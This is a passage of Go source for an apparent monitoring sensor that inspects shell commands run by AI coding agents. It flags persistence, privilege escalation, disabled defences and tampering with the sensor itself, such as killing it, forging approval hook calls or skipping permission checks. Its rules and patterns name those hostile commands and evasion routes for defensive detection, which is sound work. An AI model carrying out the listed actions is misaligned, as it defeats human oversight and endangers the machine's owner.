	case "rm", "unlink":
	case "mv":
		for _, a := range c.Args[1:] { // --exchange, or -S with a value that looks like the target
			if strings.HasPrefix(a.Text, "-") && strings.Trim(a.Text, "-finv") != "" {
				return nil
			}
		}
		ops = ops[:max(0, len(ops)-1)]
	default:
		return nil
	}
	gone := map[string]bool{}
	for _, o := range ops {
		gone[o.Text] = true
	}
	for _, r := range c.Redirs {
		delete(gone, r.Target.Text)
	}
	return gone
}

func (j *judge) hostChanges() {
	c := j.c
	gone := j.removed()
	for _, w := range j.written() {
		p, _ := normal(w.Text, c.Dir, j.cwd)
		if id := pathRules(p); id != "" {
			kind := KindFile
			if id == HostPersistence && gone[w.Text] {
				kind = KindRemoved
			}
			j.f.addFound(id, kind, shell.Join(c.Dir, cmp.Or(w.Shown, w.Text)))
		}
	}
	add := j.f.add
	switch c.Name() {
	case "crontab":
		if !c.Has("-l") {
			add(HostPersistence)
		}
	case "at", "batch":
		if len(c.Args) > 1 && !c.Has("-l") {
			add(HostPersistence)
		}
	case "launchctl":
		if c.Has("load", "bootstrap", "enable", "submit") {
			add(HostPersistence)
		}
	case "systemctl":
		if c.Has("enable", "link") {
			add(HostPersistence)
		}
		if c.Has("stop", "disable", "mask") && hasPrefix(c, "auditd", "firewalld", "ufw", "apparmor", "nftables", "falco", "tetragon", "osquery", "clamav", "fail2ban", "rsyslog") {
			j.f.addSays(HostDefenceOff, stopsGuard)
		}
	case "schtasks", "reg":
		if c.Has("/create", "/Create") || c.Has("add", "ADD") && strings.Contains(strings.ToLower(c.Text()), `currentversion\run`) {
			add(HostPersistence)
		}
	case "osascript":
		if strings.Contains(strings.ToLower(c.Text()), "login item") {
			add(HostPersistence)
		}
	case "git":
		if sub, rest := gitSub(j.withoutTameSettings(c)); sub == "config" || sub == "-c" {
			t := strings.ToLower(strings.Join(rest, " "))
			for _, k := range []string{"core.hookspath", "core.fsmonitor", "core.sshcommand", "core.pager", "core.editor", "credential.helper", "filter.", "alias."} {
				// A key alone reads the setting; a value after it writes.
				if i := strings.Index(t, k); i >= 0 && strings.ContainsAny(strings.TrimSpace(t[i:]), " =") {
					if k == "alias." && !strings.Contains(t, "!") {
						continue
					}
					add(HostPersistence)
				}
			}
			if strings.Contains(t, "http.sslverify") && strings.Contains(t, "false") {
				add(HostDefenceOff)
			}
		}
	case "visudo", "useradd", "adduser", "dseditgroup", "chpasswd", "nsenter", "insmod", "modprobe", "kextload", "setcap":
		add(HostPrivilege)
	case "passwd":
		add(HostPrivilege)
	case "usermod", "gpasswd":
		add(HostPrivilege)
	case "dscl":
		if c.Has("-create", "-append", "-passwd", "create", "append") {
			add(HostPrivilege)
		}
	case "chmod":
		for _, o := range operands(c) {
			if reSetuid.MatchString(o.Text) {
				add(HostPrivilege)
			}
			break
		}
	case "docker", "podman", "nerdctl":
		if c.Has("--privileged", "--pid=host") || hostMount(c) {
			add(HostPrivilege)
		}
	case "csrutil":
		if c.Has("disable", "authenticated-root") {
			add(HostDefenceOff)
		}
	case "spctl":
		if c.Has("--master-disable", "--global-disable") {
			add(HostDefenceOff)
		}
	case "setenforce":
		if c.Has("0", "Permissive", "permissive") {
			add(HostDefenceOff)
		}
	case "ufw", "auditctl", "fdesetup":
		if c.Has("disable", "reset", "-D") || c.Name() == "auditctl" && c.Has("-e0") || c.Has("-e") && c.Has("0") {
			add(HostDefenceOff)
		}
	case "iptables", "ip6tables", "nft":
		if c.Has("-F", "--flush") || c.Has("flush") {
			add(HostDefenceOff)
		}
	case "pfctl":
		if shortFlag(c, "dF") {
			add(HostDefenceOff)
		}
	case "xattr":
		if c.Has("com.apple.quarantine") && shortFlag(c, "d") || shortFlag(c, "c") {
			add(HostDefenceOff)
		}
	case "history":
		if shortFlag(c, "c") {
			add(HostDefenceOff)
		}
	case "unset":
		if c.Has("HISTFILE") {
			add(HostDefenceOff)
		}
	case "set-mppreference", "netsh", "wevtutil", "clear-eventlog":
		t := strings.ToLower(c.Text())
		if strings.Contains(t, "disable") || strings.Contains(t, "state off") || strings.Contains(t, " cl ") || c.Name() == "clear-eventlog" {
			add(HostDefenceOff)
		}
	case "claude":
		if c.Has("--dangerously-skip-permissions", "bypassPermissions", "--permission-mode=bypassPermissions", "--allow-dangerously-skip-permissions") || c.Has("mcp") && c.Has("add", "add-json") {
			add(GuardAgentSettings)
		}
	}
}

var reSetuid = regexp.MustCompile(`^(?:[augo]*u?[augo]*\+[rwx]*s|[2467]\d{3})$`)

// hostMount spots -v /:/host, -v /etc:..., and the Docker socket.
func hostMount(c *shell.Command) bool {
	for i, a := range c.Args {
		t := a.Text
		if t == "-v" || t == "--volume" || t == "--mount" {
			if i+1 == len(c.Args) {
				break
			}
			t = c.Args[i+1].Text
		} else if r, ok := strings.CutPrefix(t, "--volume="); ok {
			t = r
		} else if r, ok := strings.CutPrefix(t, "--mount="); ok {
			t = r
		} else {
			continue
		}
		if strings.Contains(t, "docker.sock") {
			return true
		}
		for _, kv := range strings.Split(t, ",") {
			if s, ok := strings.CutPrefix(kv, "source="); ok {
				t = s + ":"
			} else if s, ok := strings.CutPrefix(kv, "src="); ok {
				t = s + ":"
			}
		}
		src, _, ok := strings.Cut(t, ":")
		if ok && (src == "/" || src == "/etc" || src == "/root" || src == "~" || src == "/var/run") {
			return true
		}
	}
	return false
}

// gitSub returns git's subcommand and what follows it. `git -c k=v ...`
// returns "-c" when a -c option is given.
func gitSub(c *shell.Command) (string, []string) {
	a := texts(c.Args)
	for i := 1; i < len(a); i++ {
		switch {
		case a[i] == "-c" && i+1 < len(a):
			if k := strings.ToLower(a[i+1]); strings.HasPrefix(k, "core.") || strings.HasPrefix(k, "credential.") || strings.HasPrefix(k, "http.") || strings.HasPrefix(k, "alias.") || strings.HasPrefix(k, "filter.") {
				return "-c", a[i+1:]
			}
			i++
		case slices.Contains([]string{"-C", "--git-dir", "--work-tree", "--namespace", "--config-env", "--super-prefix", "--attr-source"}, a[i]):
			i++
		case strings.HasPrefix(a[i], "-"):
		default:
			return a[i], a[i+1:]
		}
	}
	return "", nil
}

// tameSettings are values for git's -c that start nothing of their own: the
// message stays as it is, or the output goes to the screen as it is.
var tameSettings = []string{"core.editor=true", "core.editor=/bin/true", "core.editor=/usr/bin/true", "core.editor=:", "core.pager=cat", "core.pager=", "sequence.editor=true", "sequence.editor=:"}

// besideTame are settings that name no program, whatever their value: the
// author, colours, and how git writes names, advice and conflicts.
var besideTame = []string{"user.name", "user.email", "color.ui", "color.diff", "color.status", "core.quotepath", "advice.detachedhead", "merge.conflictstyle"}

// tameVerbs are the everyday commands of git that run no command they are
// given. Not clone, whose own -c stays in the new repository.
var tameVerbs = []string{"add", "am", "blame", "branch", "checkout", "cherry-pick", "commit", "describe", "diff", "fetch", "log", "ls-files", "ls-tree", "merge", "merge-base", "pull",
	"push", "range-diff", "rebase", "reflog", "restore", "rev-list", "rev-parse", "revert", "shortlog", "show", "stash", "status", "switch", "tag"}

// withoutTameSettings is a git command without its harmless -c settings, if
// every setting it is given is harmless and spelled out, and nothing else on
// the line could change what they do. Otherwise the command stays as it is. So
// it does inside another command's text, with xargs or parallel on the line,
// whose -I can put another text in place of any word, and with a variable that
// git reads: GIT_EDITOR wins over the setting.
func (j *judge) withoutTameSettings(c *shell.Command) *shell.Command {
	if len(c.Assign) > 0 || c.Depth > 0 {
		return c
	}
	for _, p := range j.pipes {
		if anyCmd(p, func(o *shell.Command) bool {
			gitReads := func(s string) bool { return strings.HasPrefix(s, "GIT_") || strings.HasPrefix(s, "PATH=") }
			return o.Has(shell.XArgs) || slices.ContainsFunc(o.Assign, gitReads) || slices.ContainsFunc(slices.Concat(o.Front, o.Args), func(w shell.Word) bool {
				return gitReads(w.Text) || slices.Contains([]string{"xargs", "gxargs", "parallel", "sem", "rush"}, w.Text[strings.LastIndex(w.Text, "/")+1:])
			})
		}) {
			return c
		}
	}
	var args []shell.Word
	found, i := false, 0
	for i = 1; i < len(c.Args) && strings.HasPrefix(c.Args[i].Text, "-"); i++ {
		switch o := c.Args[i]; {
		case o.Text == "--no-pager" || o.Text == "-P" || o.Text == "--no-optional-locks":
			args = append(args, o)
		case i+1 < len(c.Args) && (o.Text == "-C" || o.Text == "-c"):
			i++
			w := c.Args[i]
			if !spelledOut(w) {
				return c
			}
			k, v, _ := strings.Cut(w.Text, "=")
			k = strings.ToLower(k)
			switch {
			case o.Text == "-C" || slices.Contains(besideTame, k):
				args = append(args, o, w)
			case slices.Contains(tameSettings, k+"="+v) && strings.Contains(w.Text, "="):
				found = true
			default:
				return c
			}
		default:
			return c // an option that could hold a setting
		}
	}
	if !found || i >= len(c.Args) || !slices.Contains(tameVerbs, c.Args[i].Text) {
		return c
	}
	if c.Args[i].Text == "rebase" && slices.ContainsFunc(c.Args[i:], func(w shell.Word) bool {
		return strings.HasPrefix(w.Text, "--ex") || strings.HasPrefix(w.Text, "-") && !strings.HasPrefix(w.Text, "--") && strings.Contains(w.Text, "x")
	}) {
		return c // --exec
	}
	d := *c
	d.Args = slices.Concat(c.Args[:1], args, c.Args[i:])
	return &d
}

// spelledOut reports that a word is written as it is, but for its quotes.
func spelledOut(w shell.Word) bool {
	return w.Src != "" && !w.Glob && !strings.ContainsAny(w.Src, "$`{") && strings.NewReplacer(`"`, "", "'", "").Replace(w.Src) == w.Text
}

// gitVerb returns git's subcommand, whatever settings stand before it.
func gitVerb(c *shell.Command) string {
	d := *c
	for i := 1; i+1 < len(d.Args) && strings.HasPrefix(d.Args[i].Text, "-"); i++ {
		switch d.Args[i].Text {
		case "-c":
			d.Args = slices.Concat(d.Args[:i], d.Args[i+2:])
			i--
		case "-C", "--git-dir", "--work-tree", "--namespace", "--config-env", "--super-prefix", "--attr-source":
			i++
		}
	}
	sub, _ := gitSub(&d)
	return sub
}

// ---- the sensor itself ----

var (
	helpCommands  = []string{"ask", "answer", "contact"}
	reHelpCommand = regexp.MustCompile(`aiaiowe-sensor(?:\.exe)?["']?\s+["']?(?:(?:ask|answer|contact|hook-send)\b|review(?:[\s"',;|&)]|$))`)
)

func (j *judge) guard() {
	c := j.c
	t := strings.ToLower(c.Text())
	if !j.script && j.answersInstaller() {
		j.f.add(GuardTamper)
	}
	// A hook call the agent makes itself could forge a person's approval.
	if reHookPath.MatchString(plainURL(t)) && allLoopback(commandHosts(c, texts(c.Args))) {
		j.f.add(GuardTamper)
	}
	if j.sendsHook() {
		first := !slices.Contains(j.f.ids, GuardTamper) || j.f.verb
		j.f.add(GuardTamper)
		j.f.verb = first && !c.Has("hook-send") && j.c.Name() == "aiaiowe-sensor"
	}
	if isInterpreter(c.Name()) && writesOwnFiles(c.Text()+"\n"+c.Heredoc+"\n"+c.Input, inlinePlace(c, j.inOwnFolder())) || j.cmdletWrites() {
		j.f.add(GuardTamper)
	}
	own := runsSensor(c)
	if own && j.changesSensor() || !own && j.approves() {
		first := !slices.Contains(j.f.ids, GuardTamper) || j.f.marks || j.f.unnamed
		j.f.add(GuardTamper)
		// Another program can have a "hosts forget" too.
		j.f.unnamed = first && !own && strings.ContainsAny(c.Args[0].Text, "$`")
		j.f.marks = first && !j.f.unnamed && c.Args[1].Text == "review"
		j.f.verb = first && own && slices.Contains([]string{"hosts", "project", "targets"}, c.Args[1].Text) && !c.Has("trust", "forget")
	}
	if !strings.Contains(t, "aiaiowe") && !strings.Contains(t, "tetragon") {
		return
	}
	hit := false
	switch c.Name() {
	case "kill", "pkill", "killall", "taskkill", "stop-process":
		hit = true
	case "launchctl":
		hit = c.Has("unload", "bootout", "remove", "stop", "disable", "kill")
	case "systemctl", "service":
		hit = c.Has("stop", "disable", "mask", "kill")
	case "brew", "apt", "apt-get", "dnf":
		hit = c.Has("uninstall", "remove", "rm", "unlink", "purge")
	case "aiaiowe-uninstall", "uninstall.sh":
		hit = true
	case "script", "expect", "unbuffer", "tmux", "screen", "socat", "osascript":
		// These can stand in for the person's terminal.
		hit = reHelpCommand.MatchString(t)
	}
	if hit {
		j.f.add(GuardTamper)
	}
}

// runsSensor reports a command that is this program, also when its name is a
// pattern or comes from another command.
func runsSensor(c *shell.Command) bool {
	if len(c.Args) == 0 {
		return false
	}
	name, prog := c.Name(), c.Args[0]
	switch {
	case name == sensorName:
		return true
	case len(c.Args) < 2:
		return false
	case strings.ContainsAny(prog.Src, "$`") && (holdsSensor(prog.Src) || holdsSensor(prog.Text)):
		return true // "$(command -v aiaiowe-sensor)"
	}
	// A comment in JavaScript starts with a lone * too.
	return namesSensor(prog, name) && (strings.Contains(name, "sensor") || strings.Contains(name, "aiaiowe") || strings.Contains(prog.Text, "/") && strings.Trim(name, "*") != "")
}

const sensorName = "aiaiowe-sensor"

// holdsSensor reports a program word, part of which is known only when it runs,
// with the sensor's name in it.
func holdsSensor(w string) bool {
	if strings.Contains(w, "$(") || strings.Contains(w, "`") {
		return strings.Contains(w, sensorName)
	}
	return reNamesSensor.MatchString(w)
}

// reNamesSensor is the program and not a folder of that name.
var reNamesSensor = regexp.MustCompile(sensorName + `(?:[^\w/-]|$)`)

// namesSensor reports a pattern that can be the program's name.
func namesSensor(prog shell.Word, name string) bool {
	if !prog.Glob && !strings.Contains(name, "{") {
		return false
	}
	if strings.Contains(name, "[[") || strings.Contains(name, "{") { // [[:alpha:]], {r,}
		return strings.Contains(name, "aiaiowe") || strings.Contains(name, "-sens")
	}
	ok, err := path.Match(strings.ReplaceAll(name, "[!", "[^"), sensorName)
	return ok || err != nil && strings.Contains(name, "aiaiowe")
}

// approves reports the words of an approval after a program that is not
// spelled out: a variable, a pattern, or a link to the sensor.
func (j *judge) approves() bool {
	c := j.c
	if len(c.Args) < 2 {
		return false
	}
	prog, verb, does := c.Args[0], c.Args[1].Text, c.Has("trust", "forget")
	switch {
	case slices.Contains([]string{"hosts", "project", "targets"}, verb):
	case verb == "review":
		does = c.Has("-all", "--all") && (c.Has("needed", "not-needed") || slices.ContainsFunc(c.Args[2:], func(w shell.Word) bool { return strings.ContainsAny(w.Text, "$`") })) || slices.ContainsFunc(c.Args, func(w shell.Word) bool { return reMarksAll.MatchString(w.Text) })
		if does && strings.Contains(prog.Text, "/") {
			return true
		}
	default:
		does = false
	}
	if prog.Glob || strings.ContainsAny(prog.Text, "$`") {
		return does
	}
	return (does || slices.Contains(helpCommands, verb) || verb == "review" && !reviewHelp(c)) && linksToSensor(scriptPath(prog.Text, c.Dir, j.cwd))
}

// linksToSensor reports a link on this machine that leads to the program.
func linksToSensor(p string) bool {
	if p == "" {
		return false
	}
	to, err := filepath.EvalSymlinks(p)
	return err == nil && filepath.Base(to) == sensorName
}

// inOwnFolder: the command runs in the sensor's folder, after a cd.
func (j *judge) inOwnFolder() bool {
	return sensorFolder(j.c.Dir, j.cwd)
}

func sensorFolder(dir, cwd string) bool { return inSensorFolder(".", dir, cwd) }

// inSensorFolder reports a path that is in the sensor's folder, or is it.
func inSensorFolder(p, dir, cwd string) bool {
	p, _ = normal(p, dir, cwd)
	if homeDir != "" { // one that is not in /home or /Users
		if r, ok := strings.CutPrefix(p, strings.ToLower(homeDir)+"/"); ok {
			p = "~/" + r
		}
	}
	return p == "~/.aiaiowe" || strings.HasPrefix(p, "~/.aiaiowe/")
}

// reCodeFlag is an option that holds the code, or has it next: -Bc, --eval=x.
var reCodeFlag = map[string]*regexp.Regexp{
	"python": regexp.MustCompile(`^-[A-Za-z]*c`),
	"node":   regexp.MustCompile(`^(?:-[a-z]*[ep]|--eval|--print)(?:$|=)`),
}

// inlinePlace is the place of code in the command line itself: its arguments
// follow -c or -e and the code, or the - that stands for standard input.
func inlinePlace(c *shell.Command, inside bool) codePlace {
	lang := family(c.Name())
	for i := 1; i < len(c.Args); i++ {
		t := c.Args[i].Text
		if t == "-" {
			return placeOf(lang, false, inside, argTexts(c.Args[i+1:]))
		}
		re := reCodeFlag[lang]
		if !isCodeFlag(lang, t) && (re == nil || !re.MatchString(t)) {
			continue
		}
		if i++; !strings.Contains(t, "=") && !(lang == "python" && !strings.HasSuffix(t, "c")) {
			i++ // the code is a word of its own
		}
		after := argTexts(c.Args[min(i, len(c.Args)):])
		if len(after) > 0 && after[0] == "--" && lang != "python" {
			after = after[1:]
		}
		return placeOf(lang, true, inside, after)
	}
	return codePlace{inside: inside}
}

var (
	// PowerShell's commands that change a file, and what their first words
	// are: p a path, v a value, r a path that is only read.
	writeCmdlets = map[string]string{
		"set-content": "pv", "sc": "pv", "add-content": "pv", "ac": "pv", "clear-content": "p", "clc": "p", "out-file": "pv", "tee-object": "p", "export-csv": "pv", "epcsv": "pv", "export-clixml": "p", "set-item": "pv", "si": "pv", "clear-item": "p", "cli": "p", "start-transcript": "p", "expand-archive": "rp", "compress-archive": "rp",
		"remove-item": "p", "ri": "p", "del": "p", "erase": "p", "rd": "p", "new-item": "p", "ni": "p", "move-item": "pp", "mi": "pp", "move": "pp", "mv": "pp", "rename-item": "pp", "rni": "pp", "ren": "pp", "copy-item": "rp", "cpi": "rp", "copy": "rp", "cp": "rp",
	}
	// Their options that take a value which is not a path.
	valueOptions = []string{"value", "exclude", "include", "filter", "encoding", "itemtype", "type", "inputobject", "delimiter", "width", "credential", "stream", "erroraction", "errorvariable", "warningaction", "warningvariable", "informationaction", "informationvariable", "outvariable", "outbuffer", "pipelinevariable", "variable", "progressaction", "usequotes", "quotefields"}
	reProvider   = regexp.MustCompile(`(?i)^(?:[\w.\\]*\\)?filesystem::`)
	reNamedPath  = regexp.MustCompile(`(?i)^[-–—―](?:pat|lit|des)`)
	reOwnPath    = regexp.MustCompile(`(?i)^(?:(?:~|\$|/|\\|[a-z]:)[\w~$:{}()./\\ -]*[/\\]|(?:\.[/\\])*)\.aiaiowe(?:[/\\][^\s]*)?$`)
	reGoTo       = regexp.MustCompile(`(?i)(^|[;&|{(\n]\s*)(?:set-location|push-location|sl)((?:\s+-(?:literal)?path)?\s)`)
)

// cmdletWrites reports a PowerShell command that writes to the sensor's
// folder, also one in the block of a loop. Copying out of it is fine, and so
// is text about it.
func (j *judge) cmdletWrites() bool {
	args := j.c.Args
	for i, a := range args {
		name := strings.ToLower(a.Text)
		_, ok := writeCmdlets[name]
		if !ok { // Microsoft.PowerShell.Management\Set-Content
			name = strings.ToLower(a.Src[strings.LastIndexByte(a.Src, '\\')+1:])
			_, ok = writeCmdlets[name]
			ok = ok && len(name) < len(a.Src)
		}
		if ok && (i == 0 || slices.Contains([]string{"foreach-object", "foreach", "%"}, j.c.Name())) && (j.cmdletTarget(name, false, args[i+1:]) || j.cmdletTarget(name, true, args[i+1:])) {
			return true
		}
		if i > 200 {
			break
		}
	}
	return false
}

// cmdletTarget reads the words after one of writeCmdlets. What -v and -c stand
// for depends on the command: -Value or -Verbose, -Credential or -Confirm. So
// it is asked twice, with takes saying that a value follows them.
func (j *judge) cmdletTarget(cmdlet string, takes bool, args []shell.Word) bool {
	kinds := writeCmdlets[cmdlet]
	if name := j.c.Name(); (name == "cp" || name == "mv") && !slices.ContainsFunc(args, func(w shell.Word) bool { return reNamedPath.MatchString(w.Text) }) {
		return false // the shell's own, see written
	}
	inside := j.inOwnFolder()
	target := func(t string) bool {
		return slices.ContainsFunc(strings.Split(t, ","), func(t string) bool {
			t = reProvider.ReplaceAllString(strings.Trim(strings.TrimSpace(t), `"'()@“”„‘’‚‛`), "")
			return reOwnPath.MatchString(t) || strings.Contains(strings.ToLower(t), ".aiaiowe") && !strings.ContainsAny(t, " \t\n") && inSensorFolder(strings.ReplaceAll(t, `\`, "/"), j.c.Dir, j.cwd) || inside && t != "" && !strings.ContainsAny(path.Clean(t), `/\~$`)
		})
	}
	n, next := 0, byte(0)
	for _, a := range args {
		t, src, kind := a.Text, a.Src, next
		next = 0
		for _, dash := range []string{"–", "—", "―"} { // PowerShell takes them all
			if r, ok := strings.CutPrefix(t, dash); ok {
				t = "-" + r
			}
		}
		if kind == 0 && strings.HasPrefix(t, "-") {
			flag, v, joined := strings.Cut(strings.ToLower(t[1:]), ":")
			is := func(names ...string) bool {
				return flag != "" && slices.ContainsFunc(names, func(n string) bool { return strings.HasPrefix(n, flag) })
			}
			switch {
			case is("path", "literalpath", "pspath") || flag == "lp":
				kind = kinds[0]
				if n == 0 {
					n = 1
				}
			case is("destinationpath", "target"), is("newname") && kinds == "pp", flag == "n" && kinds == "p", is("filepath") && (len(flag) > 3 || cmdlet == "out-file" || cmdlet == "tee-object"), flag == "name":
				kind = 'p'
			case takes && (flag == "v" || flag == "c"):
				kind = 'v'
			case flag == "v" || flag == "ve" || flag == "f" || flag == "c", flag != "" && strings.HasPrefix("includetypeinformation", flag) && (cmdlet == "export-csv" || cmdlet == "epcsv"),
				flag != "" && strings.HasPrefix("includeinvocationheader", flag) && cmdlet == "start-transcript", flag == "u" || flag == "us" || flag == "use":
				continue // -Verbose, -Force, -Confirm, -UseCulture
			case is(valueOptions...), slices.Contains([]string{"ea", "ev", "wa", "wv", "ov", "ob", "pv", "iv", "infa", "proga"}, flag):
				kind = 'v'
			default:
				continue // a switch, such as -Recurse
			}
			if !joined || v == "" {
				next = kind
				continue
			}
			t, src = v, ""
		} else if kind == 0 {
			kind = kinds[min(n, len(kinds)-1)]
			n++
		}
		if kind == 'p' && (target(t) || strings.Contains(src, ".aiaiowe") && target(src)) {
			return true
		}
		if strings.HasSuffix(t, ",") {
			next = kind // the list goes on
		}
	}
	return false
}

// changesSensor reports the sensor's commands that only a person may run.
// list and check just read. Only a person approves a host, a test target or a
// project's settings, says whether a question was needed, and asks a contact
// for help. What a contact wrote is someone else's text and could steer an
// agent.
func (j *judge) changesSensor() bool {
	c := j.c
	if c.Has("hosts", "project", "targets") && c.Has("trust", "forget") || c.Has(helpCommands...) || c.Has("review") && !reviewHelp(c) {
		return true
	}
	return len(c.Args) > 2 && slices.Contains([]string{"hosts", "project", "targets"}, c.Args[1].Text) && openVerb(c.Args[2:])
}

var reMarksAll = regexp.MustCompile("^--?all=(?:(?:not-)?needed$|.*[$`])")

var reOnlyVariable = regexp.MustCompile(`^\$\{?\w+\}?$`)

// openVerb reports that what stands for list or trust is not spelled out:
// hosts $V x.example, project tr?st .
func openVerb(args []shell.Word) bool {
	open := func(w shell.Word) bool {
		return (w.Glob || strings.ContainsAny(w.Text, "$`{")) && !reMakeArgs.MatchString(w.Text)
	}
	for i := 0; i < len(args); i++ {
		t := args[i].Text
		if !strings.HasPrefix(t, "-") {
			return open(args[i])
		}
		if (t == "-config" || t == "--config") && i+1 < len(args) {
			// Without quotes the shell makes several words of it.
			if i++; !args[i].Quoted && reOnlyVariable.MatchString(args[i].Text) {
				return true
			}
		}
	}
	return false
}

// reviewHelp: exactly `aiaiowe-sensor review -h`, which marks nothing.
func reviewHelp(c *shell.Command) bool {
	return len(c.Args) == 3 && c.Args[1].Text == "review" && slices.Contains([]string{"-h", "-help", "--help"}, c.Args[2].Text)
}

// sendsHook: a command that runs, or may run, `aiaiowe-sensor hook-send`. Only
// Claude Code hands over hook calls (see /v0/hook/ above).
func (j *judge) sendsHook() bool {
	const sensor = "aiaiowe-sensor"
	c := j.c
	if len(c.Args) < 2 {
		return false
	}
	name, prog, verb := c.Name(), c.Args[0], c.Args[1]
	if reMaybeFlag.MatchString(verb.Text) && len(c.Args) > 2 {
		verb = c.Args[2] // ${VERBOSE:+-v} is a flag or nothing
	}
	open := func(w shell.Word) bool { return w.Glob || strings.ContainsAny(w.Text, "$`") }
	is := name == sensor
	// Text that is not a command, such as a comment in JavaScript, starts with
	// a lone * too.
	if !is && (verb.Text == "hook-send" || strings.Contains(name, "sensor") || strings.Contains(name, "aiaiowe")) {
		is = namesSensor(prog, name)
	}
	switch {
	case is:
		if c.Has("hook-send") {
			return true
		}
		if len(verb.Values) > 0 && !verb.More {
			return slices.Contains(verb.Values, "hook-send") || slices.ContainsFunc(verb.Values, func(v string) bool { return !reVerb.MatchString(v) })
		}
		// A script that passes its own arguments on is ordinary. So is a
		// Makefile with $(ARGS).
		own := j.script && (rePositional.MatchString(verb.Text) || reMakeArgs.MatchString(verb.Text))
		return (verb.Glob || !reVerb.MatchString(verb.Text)) && !own
	case verb.Text == "hook-send":
		// The program by another name: a link, a copy, a variable. Other
		// programs have a hook-send too, so something else must point at ours.
		return (open(prog) || strings.Contains(prog.Text, "/") || prog.Text == "{}") &&
			slices.ContainsFunc(c.Args[2:], func(w shell.Word) bool {
				return open(w) || w.Text == shell.XArgs || reSensorSign.MatchString(plainURL(w.Text))
			})
	case name == "ln" || name == "cp" || name == "install":
		// The name that the kernel layer and the rule above go by.
		w := operands(c)
		if n := len(w); n > 0 && !shortFlag(c, "t") && !hasPrefix(c, "--target-directory") {
			w = w[:n-1]
		}
		return slices.ContainsFunc(w, func(w shell.Word) bool {
			t := shell.Join(c.Dir, w.Text)
			if j.cwd != "" && !path.IsAbs(t) {
				t = j.cwd + "/" + t
			}
			t = path.Clean(t)
			return path.Dir(t) == "/usr/local/bin" && (path.Base(t) == sensor || len(strings.Trim(path.Base(t), "*")) > 1 && namesSensor(w, path.Base(t))) || strings.ContainsAny(w.Src, "$`") && reWhichSensor.MatchString(w.Src)
		})
	}
	return false
}

var (
	rePositional = regexp.MustCompile(`^\$(?:[1-9@*]|\{[1-9@*]\}|\{[1-9]:?-(?:check|version|help|serve)\})$`)
	// How a Makefile's $(ARGS) reads if no value is known.
	reMakeArgs    = regexp.MustCompile(`^\$\$\$\{[A-Z][A-Z_]*\}$`)
	reWhichSensor = regexp.MustCompile("(?:command -v|which|type -p|whence)\\s+[\"']?" + sensorName)
	reMaybeFlag   = regexp.MustCompile(`^\$\{[A-Za-z_][A-Za-z0-9_]*:?\+-{1,2}[a-z][a-z-]*\}$`)
	// hookPath is the path of a hook call in plainURL's writing, where ? is
	// one letter that curl fills in and a comma is between the words of its
	// lists. Other services have a /v0/webhooks/.
	hookPath     = `/[v?][0?]/(?:[h?][o?][o?][k?]|[^/\s]*,[^/\s]*[h?][o?][o?][k?][^/\s]*|[^/\s]*[h?][o?][o?][k?][^/\s]*,[^/\s]*)/`
	reHookPath   = regexp.MustCompile(hookPath)
	reSensorSign = regexp.MustCompile(`localhost|127\.\d|\[::1\]|` + hookPath)
	reCurlRange  = regexp.MustCompile(`\[[^\]/\s]{1,40}\]`)
	reDotSlash   = regexp.MustCompile(`/(?:\.?/)+`)
	// reVerb is a word that is spelled out, not one that arrives from a
	// variable, another command or xargs.
	reVerb = regexp.MustCompile(`^-{0,2}[a-z][a-z-]*$`)
)

// plainURL writes an address in a command the way a server reads it: percent
// signs decoded, curl's braces dropped, one letter for its ranges.
func plainURL(t string) string {
	if !strings.ContainsAny(t, "%{[") && !strings.Contains(t, "//") && !strings.Contains(t, "/./") {
		return t
	}
	for range 2 {
		t = reHexByte.ReplaceAllStringFunc(t, func(s string) string {
			n, _ := strconv.ParseUint(s[1:], 16, 8)
			return string(rune(n))
		})
	}
	t = reCurlRange.ReplaceAllStringFunc(t, func(s string) string {
		if strings.Contains(s, "::") {
			return s // an address
		}
		return "?"
	})
	return strings.ToLower(reDotSlash.ReplaceAllString(strings.NewReplacer("{", "", "}", "").Replace(t), "/"))
}

var reHexByte = regexp.MustCompile(`%[0-9A-Fa-f]{2}`)

// answersInstaller: a command that answers a question which the installer asks
// a person: whether project threads may write to this session, and whether the
// threat feed is on. The installer's own script does so too, after it asked.
func (j *judge) answersInstaller() bool {
	c := j.c
	set := func(s string) bool { return reInstallerAnswer.MatchString(s) && !reSafeAnswer.MatchString(s) }
	if slices.ContainsFunc(c.Assign, set) {
		return true
	}
	switch c.Name() {
	case "", "export", "declare", "typeset", "local", "readonly", "env", "read":
		return slices.ContainsFunc(texts(c.Args), func(s string) bool { return set(s) || s == "AIAIOWE_PROJECT_CHAT" || s == "AIAIOWE_FEED" })
	case "printf":
		w := texts(c.Args)
		i := slices.Index(w, "-v")
		return i >= 0 && i+1 < len(w) && (w[i+1] == "AIAIOWE_PROJECT_CHAT" || w[i+1] == "AIAIOWE_FEED")
	case "aiaiowe-sensor":
		return slices.ContainsFunc(texts(c.Args), reChatOnly.MatchString)
	case "aiaiowe-install", "install.sh", "sh", "bash", "zsh", "dash", "ksh":
		return c.Has("-project-chat", "-no-feed")
	}
	return false
}

var (
	reInstallerAnswer = regexp.MustCompile(`^AIAIOWE_(?:PROJECT_CHAT|FEED)=`)
	// Refusing the messages and turning the feed on weaken nothing.
	reSafeAnswer = regexp.MustCompile(`^AIAIOWE_(?:PROJECT_CHAT=(?:off)?|FEED=(?:on)?)$`)
	reChatOnly   = regexp.MustCompile(`^--?project-chat-only\b`)
)

// reUnverified: options that skip the TLS or SSH identity check, or send a
// host name to an address of the caller's choosing.
var reUnverified = regexp.MustCompile(`(?i)(?:^|\s)(?:--insecure|--no-check-certificate|--resolve|--connect-to|--trusted-host|-SkipCertificateCheck)\b` +
	`|StrictHostKeyChecking\W+(?:no|off)\b|UserKnownHostsFile\W+/dev/null|(?:^|\s)-o\s*HostName\b` +
	`|http\.(?:\S+\.)?sslVerify\W+(?:false|0|no|off)\b|\bGIT_SSL_NO_VERIFY=|\bPYTHONHTTPSVERIFY=0|strict-ssl\W+false` +
	`|\bverify\s*=\s*False\b|_create_unverified_context|rejectUnauthorized\W+false|\bNODE_TLS_REJECT_UNAUTHORIZED`)

// unverifiedWords: every match of reUnverified holds one of these. Looking
// for them first is much faster on a long command.
var unverifiedWords = []string{"host", "insecure", "no-check-certificate", "resolve", "connect-to", "skipcertificatecheck",
	"verify", "strict-ssl", "unverified", "unauthorized"}

func unverified(t string) bool {
	l := strings.ToLower(t)
	return slices.ContainsFunc(unverifiedWords, func(w string) bool { return strings.Contains(l, w) }) && reUnverified.MatchString(t)
}

// identity spots a command that would not notice an impostor.
func (j *judge) identity() {
	t := strings.Join(append(j.visibleWords(), j.c.Assign...), " ")
